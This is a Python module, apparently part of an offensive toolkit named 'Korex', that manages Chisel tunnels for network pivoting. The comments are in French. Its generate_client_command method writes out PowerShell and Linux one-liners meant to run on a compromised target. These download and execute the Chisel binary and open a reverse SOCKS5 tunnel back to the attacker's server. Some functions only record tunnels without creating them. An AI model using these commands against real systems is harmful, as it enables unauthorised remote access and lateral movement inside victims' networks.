#!/usr/bin/env python3
# Korex - Chisel Tunneling Manager
# https://github.com/jpillora/chisel
# Tunnel TCP sur HTTP avec support SOCKS5

import os
import sys
import json
import time
import socket
import subprocess
import threading
import shutil
from typing import Dict, List, Optional, Tuple, Any
from pathlib import Path

# Ajouter le chemin Korex
KOREX_PATH = "/usr/share/korex"
if os.path.exists(KOREX_PATH):
    sys.path.insert(0, KOREX_PATH)

try:
    from utils.ascii_art import print_success, print_error, print_info, print_warning
    from utils.helpers import get_timestamp, ensure_dir, random_string, validate_ip, validate_port
    from utils.subprocess_wrapper import safe_subprocess, run_in_background
except ImportError:
    # Fallback
    def print_success(msg): print(f"✅ {msg}")
    def print_error(msg): print(f"❌ {msg}")
    def print_info(msg): print(f"ℹ️ {msg}")
    def print_warning(msg): print(f"⚠️ {msg}")
    def get_timestamp(): 
        from datetime import datetime
        return datetime.now().strftime("%Y%m%d_%H%M%S")
    def ensure_dir(path): 
        os.makedirs(path, exist_ok=True)
        return path
    def random_string(l=8): 
        import random, string
        return ''.join(random.choices(string.ascii_letters + string.digits, k=l))
    def validate_ip(ip): return True
    def validate_port(p): return True

class ChiselManager:
    """
    Gestionnaire de tunnels avec Chisel
    - Tunnel TCP sur HTTP
    - Proxy SOCKS5
    - Reverse tunneling
    """
    
    def __init__(self):
        """Initialise le gestionnaire Chisel"""
        self.name = "Chisel"
        self.description = "Fast TCP tunnel over HTTP"
        
        # Chemins
        self.binary_path = self._find_binary()
        self.config_dir = "/etc/korex/chisel"
        self.data_dir = "/usr/share/korex/data/chisel"
        self.logs_dir = f"{self.data_dir}/logs"
        self.tunnels_dir = f"{self.data_dir}/tunnels"
        
        # État
        self.installed = self.binary_path is not None
        self.server_process = None
        self.server_running = False
        self.server_port = None
        self.active_tunnels = []
        self.active_clients = []
        
        # Statistiques
        self.stats = {
            "total_tunnels": 0,
            "active_tunnels": 0,
            "data_transferred": 0,
            "sessions": 0
        }
        
        # Verrou pour thread-safety
        self.lock = threading.Lock()
        
        # Créer les répertoires
        ensure_dir(self.config_dir)
        ensure_dir(self.data_dir)
        ensure_dir(self.logs_dir)
        ensure_dir(self.tunnels_dir)
        
        # Vérifier l'installation
        if self.installed:
            print_success(f"Chisel trouvé: {self.binary_path}")
        else:
            print_warning("Chisel non trouvé")
    
    def _find_binary(self) -> Optional[str]:
        """
        Trouve le binaire Chisel
        
        Returns:
            Optional[str]: Chemin du binaire ou None
        """
        # Chemins possibles
        possible_paths = [
            "/usr/local/bin/chisel",
            "/usr/bin/chisel",
            "/opt/korex-tools/chisel",
            os.path.expanduser("~/go/bin/chisel")
        ]
        
        for path in possible_paths:
            if os.path.exists(path) and os.access(path, os.X_OK):
                return path
        
        # Chercher dans le PATH
        return shutil.which("chisel")
    
    def install(self) -> bool:
        """
        Installe Chisel automatiquement
        
        Returns:
            bool: True si installation réussie
        """
        print_info("Installation de Chisel...")
        
        try:
            # Télécharger la dernière version
            url = "https://github.com/jpillora/chisel/releases/latest/download/chisel_linux_amd64.gz"
            cmd = f"wget {url} -O /tmp/chisel.gz"
            subprocess.run(cmd, shell=True, check=True)
            
            # Extraire
            cmd = "gunzip -c /tmp/chisel.gz > /usr/local/bin/chisel"
            subprocess.run(cmd, shell=True, check=True)
            
            # Rendre exécutable
            os.chmod("/usr/local/bin/chisel", 0o755)
            
            # Nettoyer
            os.remove("/tmp/chisel.gz")
            
            self.binary_path = "/usr/local/bin/chisel"
            self.installed = True
            
            print_success("Chisel installé avec succès")
            return True
            
        except Exception as e:
            print_error(f"Échec installation: {e}")
            return False
    
    def start_server(self,
                     port: int = 8080,
                     reverse: bool = True,
                     socks5: bool = True,
                     auth: Optional[Tuple[str, str]] = None,
                     verbose: bool = False) -> bool:
        """
        Démarre le serveur Chisel
        
        Args:
            port: Port d'écoute
            reverse: Activer le mode reverse
            socks5: Activer le proxy SOCKS5
            auth: Authentification (username, password)
            verbose: Mode verbeux
            
        Returns:
            bool: True si serveur démarré
        """
        if not self.installed:
            print_error("Chisel n'est pas installé")
            return False
        
        if self.server_running:
            print_warning("Serveur déjà en cours d'exécution")
            return True
        
        print_info(f"Démarrage du serveur Chisel sur le port {port}...")
        
        try:
            # Construire la commande
            cmd = [self.binary_path, "server"]
            
            # Options
            cmd.extend(["-p", str(port)])
            
            if reverse:
                cmd.append("--reverse")
            
            if socks5:
                cmd.append("--socks5")
            
            if verbose:
                cmd.append("-v")
            
            if auth:
                cmd.extend(["--auth", f"{auth[0]}:{auth[1]}"])
            
            # Démarrer en arrière-plan
            log_file = f"{self.logs_dir}/server_{get_timestamp()}.log"
            with open(log_file, 'w') as f:
                self.server_process = subprocess.Popen(
                    cmd,
                    stdout=f,
                    stderr=subprocess.STDOUT,
                    stdin=subprocess.DEVNULL
                )
            
            self.server_running = True
            self.server_port = port
            
            print_success(f"Serveur Chisel démarré (PID: {self.server_process.pid})")
            print_info(f"Logs: {log_file}")
            
            # Attendre que le serveur soit prêt
            time.sleep(2)
            
            return True
            
        except Exception as e:
            print_error(f"Erreur démarrage serveur: {e}")
            return False
    
    def stop_server(self) -> bool:
        """
        Arrête le serveur Chisel
        
        Returns:
            bool: True si serveur arrêté
        """
        if not self.server_running or not self.server_process:
            print_warning("Aucun serveur en cours")
            return True
        
        try:
            self.server_process.terminate()
            self.server_process.wait(timeout=5)
            
            with self.lock:
                self.server_running = False
                self.server_process = None
                self.active_tunnels.clear()
                self.active_clients.clear()
            
            print_success("Serveur Chisel arrêté")
            return True
            
        except subprocess.TimeoutExpired:
            self.server_process.kill()
            self.server_running = False
            print_warning("Serveur tué (timeout)")
            return True
        except Exception as e:
            print_error(f"Erreur arrêt serveur: {e}")
            return False
    
    def generate_client_command(self,
                                server_ip: str,
                                server_port: int,
                                remote_port: int = 1080,
                                socks: bool = True,
                                reverse: bool = True) -> str:
        """
        Génère la commande client pour la machine cible
        
        Args:
            server_ip: IP du serveur
            server_port: Port du serveur
            remote_port: Port local pour le proxy
            socks: Activer SOCKS5
            reverse: Mode reverse
            
        Returns:
            str: Commande à exécuter sur la cible
        """
        if reverse:
            # Mode reverse: R:socks
            client_cmd = f"{server_ip}:{server_port} R:socks"
        else:
            # Mode direct: socks
            client_cmd = f"{server_ip}:{server_port} socks"
        
        # Commande pour Windows
        windows_cmd = (
            f"powershell -Command \""
            f"Invoke-WebRequest -Uri https://github.com/jpillora/chisel/releases/download/v1.9.1/chisel_1.9.1_windows_amd64.exe -OutFile C:\\Windows\\Temp\\chisel.exe; "
            f"Start-Process -NoNewWindow -FilePath C:\\Windows\\Temp\\chisel.exe -ArgumentList 'client {client_cmd}'\""
        )
        
        # Commande pour Linux
        linux_cmd = (
            f"wget -O /tmp/chisel https://github.com/jpillora/chisel/releases/download/v1.9.1/chisel_1.9.1_linux_amd64 && "
            f"chmod +x /tmp/chisel && "
            f"/tmp/chisel client {client_cmd}"
        )
        
        return f"""
# Windows:
{windows_cmd}

# Linux:
{linux_cmd}

# Après exécution, configurez votre proxy SOCKS5 sur localhost:{remote_port}
"""
    
    def connect_client(self,
                       server_ip: str,
                       server_port: int,
                       remote_port: int = 1080,
                       local_port: Optional[int] = None) -> Optional[subprocess.Popen]:
        """
        Connecte un client Chisel (côté attaquant)
        
        Args:
            server_ip: IP du serveur
            server_port: Port du serveur
            remote_port: Port distant à forward
            local_port: Port local (optionnel)
            
        Returns:
            Optional[subprocess.Popen]: Processus client
        """
        if not self.installed:
            print_error("Chisel n'est pas installé")
            return None
        
        try:
            cmd = [self.binary_path, "client"]
            
            if local_port:
                cmd.append(f"{local_port}:{server_ip}:{remote_port}")
            else:
                cmd.append(f"{server_ip}:{server_port}")
            
            # Démarrer en arrière-plan
            log_file = f"{self.logs_dir}/client_{get_timestamp()}.log"
            with open(log_file, 'w') as f:
                process = subprocess.Popen(
                    cmd,
                    stdout=f,
                    stderr=subprocess.STDOUT
                )
            
            with self.lock:
                self.active_clients.append({
                    'pid': process.pid,
                    'server': f"{server_ip}:{server_port}",
                    'remote_port': remote_port,
                    'local_port': local_port,
                    'process': process,
                    'log_file': log_file,
                    'started': get_timestamp()
                })
            
            print_success(f"Client connecté (PID: {process.pid})")
            return process
            
        except Exception as e:
            print_error(f"Erreur connexion client: {e}")
            return None
    
    def create_tunnel(self,
                     remote_host: str,
                     remote_port: int,
                     local_port: int,
                     protocol: str = "tcp") -> bool:
        """
        Crée un tunnel direct
        
        Args:
            remote_host: Hôte distant
            remote_port: Port distant
            local_port: Port local
            protocol: Protocole (tcp, udp)
            
        Returns:
            bool: True si tunnel créé
        """
        if not self.server_running:
            print_error("Serveur non démarré")
            return False
        
        tunnel_id = f"{remote_host}:{remote_port}->localhost:{local_port}"
        
        print_info(f"Création du tunnel {tunnel_id}...")
        
        with self.lock:
            self.active_tunnels.append({
                'id': tunnel_id,
                'remote_host': remote_host,
                'remote_port': remote_port,
                'local_port': local_port,
                'protocol': protocol,
                'created': get_timestamp(),
                'active': True
            })
            
            self.stats["total_tunnels"] += 1
            self.stats["active_tunnels"] = len(self.active_tunnels)
        
        print_success(f"Tunnel créé: {tunnel_id}")
        return True
    
    def list_tunnels(self) -> List[Dict]:
        """Liste les tunnels actifs"""
        return self.active_tunnels
    
    def list_clients(self) -> List[Dict]:
        """Liste les clients connectés"""
        return self.active_clients
    
    def close_tunnel(self, tunnel_id: str) -> bool:
        """
        Ferme un tunnel spécifique
        
        Args:
            tunnel_id: ID du tunnel
            
        Returns:
            bool: True si tunnel fermé
        """
        with self.lock:
            for i, tunnel in enumerate(self.active_tunnels):
                if tunnel['id'] == tunnel_id:
                    tunnel['active'] = False
                    self.active_tunnels.pop(i)
                    self.stats["active_tunnels"] = len(self.active_tunnels)
                    print_success(f"Tunnel {tunnel_id} fermé")
                    return True
        
        print_error(f"Tunnel {tunnel_id} non trouvé")
        return False
    
    def disconnect_client(self, pid: int) -> bool:
        """
        Déconnecte un client spécifique
        
        Args:
            pid: PID du client
            
        Returns:
            bool: True si client déconnecté
        """
        with self.lock:
            for i, client in enumerate(self.active_clients):
                if client['pid'] == pid:
                    try:
                        os.kill(pid, 15)  # SIGTERM
                        client['process'].wait(timeout=3)
                        self.active_clients.pop(i)
                        print_success(f"Client {pid} déconnecté")
                        return True
                    except:
                        try:
                            os.kill(pid, 9)  # SIGKILL
                            self.active_clients.pop(i)
                            print_success(f"Client {pid} tué")
                            return True
                        except:
                            print_error(f"Impossible de tuer le processus {pid}")
                            return False
        
        print_error(f"Client {pid} non trouvé")
        return False
    
    def setup_socks_proxy(self,
                          server_ip: str = "0.0.0.0",
                          server_port: int = 8080,
                          socks_port: int = 1080) -> bool:
        """
        Configure un proxy SOCKS5 complet
        
        Args:
            server_ip: IP du serveur
            server_port: Port du serveur
            socks_port: Port SOCKS5
            
        Returns:
            bool: True si configuration réussie
        """
        # Démarrer le serveur
        if not self.start_server(server_port, socks5=True):
            return False
        
        print_info(f"""
╔═══════════════════════════════════════════════════════════╗
║                PROXY SOCKS5 CONFIGURÉ                     ║
╠═══════════════════════════════════════════════════════════╣
║                                                           ║
║  Serveur: {server_ip}:{server_port}                       ║
║  Proxy SOCKS5: localhost:{socks_port}                     ║
║                                                           ║
║  Commande client à exécuter sur la cible:                 ║
║  ─────────────────────────────────────────────────────    ║
║  chisel client {server_ip}:{server_port} R:socks          ║
║                                                           ║
║  Pour utiliser le proxy:                                  ║
║  • Firefox: Preferences > Network > Settings > SOCKS5     ║
║  • curl: curl --socks5 localhost:{socks_port} example.com ║
║  • proxychains: socks5 127.0.0.1 {socks_port}             ║
║                                                           ║
╚═══════════════════════════════════════════════════════════╝
        """)
        
        return True
    
    def get_stats(self) -> Dict:
        """Retourne les statistiques"""
        return {
            **self.stats,
            "server_running": self.server_running,
            "server_port": self.server_port,
            "active_tunnels_count": len(self.active_tunnels),
            "active_clients_count": len(self.active_clients)
        }
    
    def display_menu(self):
        """Affiche le menu interactif"""
        print_info("""
╔═══════════════════════════════════════════════╗
║               CHISEL MANAGER                  ║
╠═══════════════════════════════════════════════╣
║                                               ║
║  [1] Démarrer le serveur                      ║
║  [2] Arrêter le serveur                       ║
║  [3] Configurer un proxy SOCKS5               ║
║  [4] Générer commande client                  ║
║  [5] Connecter un client                      ║
║  [6] Lister les tunnels                       ║
║  [7] Lister les clients                       ║
║  [8] Fermer un tunnel                         ║
║  [9] Déconnecter un client                    ║
║  [10] Statistiques                            ║
║  [11] Installer Chisel                        ║
║  [0] Quitter                                  ║
║                                               ║
╚═══════════════════════════════════════════════╝
        """)
        
        choice = input("Choix: ").strip()
        
        if choice == "1":
            port = int(input("Port [8080]: ").strip() or "8080")
            self.start_server(port)
        
        elif choice == "2":
            self.stop_server()
        
        elif choice == "3":
            server_port = int(input("Port serveur [8080]: ").strip() or "8080")
            socks_port = int(input("Port SOCKS5 [1080]: ").strip() or "1080")
            self.setup_socks_proxy(server_port=server_port, socks_port=socks_port)
        
        elif choice == "4":
            server_ip = input("IP du serveur: ").strip()
            server_port = int(input("Port du serveur: ").strip())
            print(self.generate_client_command(server_ip, server_port))
        
        elif choice == "5":
            server_ip = input("IP du serveur: ").strip()
            server_port = int(input("Port du serveur: ").strip())
            self.connect_client(server_ip, server_port)
        
        elif choice == "6":
            tunnels = self.list_tunnels()
            print_info(f"\nTunnels actifs: {len(tunnels)}")
            for t in tunnels:
                print(f"  • {t['id']}")
        
        elif choice == "7":
            clients = self.list_clients()
            print_info(f"\nClients connectés: {len(clients)}")
            for c in clients:
                print(f"  • PID {c['pid']}: {c['server']}")
        
        elif choice == "8":
            tunnel_id = input("ID du tunnel: ").strip()
            self.close_tunnel(tunnel_id)
        
        elif choice == "9":
            pid = int(input("PID du client: ").strip())
            self.disconnect_client(pid)
        
        elif choice == "10":
            stats = self.get_stats()
            print_info("\nStatistiques:")
            for key, value in stats.items():
                print(f"  {key}: {value}")
        
        elif choice == "11" and not self.installed:
            self.install()


# Point d'entrée pour test
if __name__ == "__main__":
    chisel = ChiselManager()
    chisel.display_menu()